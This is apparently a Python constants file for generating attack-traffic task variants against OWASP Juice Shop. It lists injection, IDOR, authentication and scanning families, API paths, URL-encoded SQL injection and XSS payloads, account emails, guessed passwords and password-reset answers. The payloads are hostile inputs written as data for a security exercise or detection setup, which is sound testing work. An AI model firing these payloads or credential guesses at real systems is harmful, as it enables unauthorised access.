"""Costanti e valori delle varianti D25 (famiglie, path e payload)."""

from __future__ import annotations

FAMIGLIE = ("injection", "accesso-idor", "autenticazione", "scanning-rate")
DIFFICOLTA = ("facile", "media", "difficile")
DIFFICOLTA_CHALLENGE = "challenge"

# Fallback usato solo fuori dal container se config.env non fornisce la lista.
DEFAULT_KNOWN_PATHS = (
    "/api/BasketItems",
    "/api/Products",
    "/rest/basket/8",
    "/rest/products/search",
)
# Percorsi nuovi per la difficoltà alta dello scanning (presenti nella wordlist).
DEFAULT_SCAN_PATHS = ("/admin", "/ftp", "/backup")

# Query/payload distinti per episodio: restano malevoli ma cambiano forma.
_INJECTION_PAYLOADS = (
    "%27%20OR%201%3D1--",
    "%27%20UNION%20SELECT%20null--",
    "%27%20AND%201%3D1--",
    "%27%20OR%20%272%27%3D%272",
    "%27%20OR%20%271%27%3D%271",
    "%22%20OR%201%3D1--",
)
_FEEDBACK_COMMENTS = (
    "%3Cscript%3Ealert(1)%3C%2Fscript%3E",
    "%27%20OR%201%3D1--",
    "%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E",
    "%3Csvg%20onload%3Dalert(1)%3E",
)
_AUTH_EMAILS = (
    "admin@juice-sh.op",
    "nonexistent@example.com",
    "jim@juice-sh.op",
    "bender@juice-sh.op",
    "user@example.com",
)
_AUTH_PASSWORDS = ("wrong", "wrongpass", "admin123", "password123", "letmein")
_RESET_EMAILS = (
    "admin@juice-sh.op",
    "jim@juice-sh.op",
    "bender@juice-sh.op",
    "stan@juice-sh.op",
)
_RESET_ANSWERS = ("wrong", "admin123", "Samuel", "Deluxe", "name")
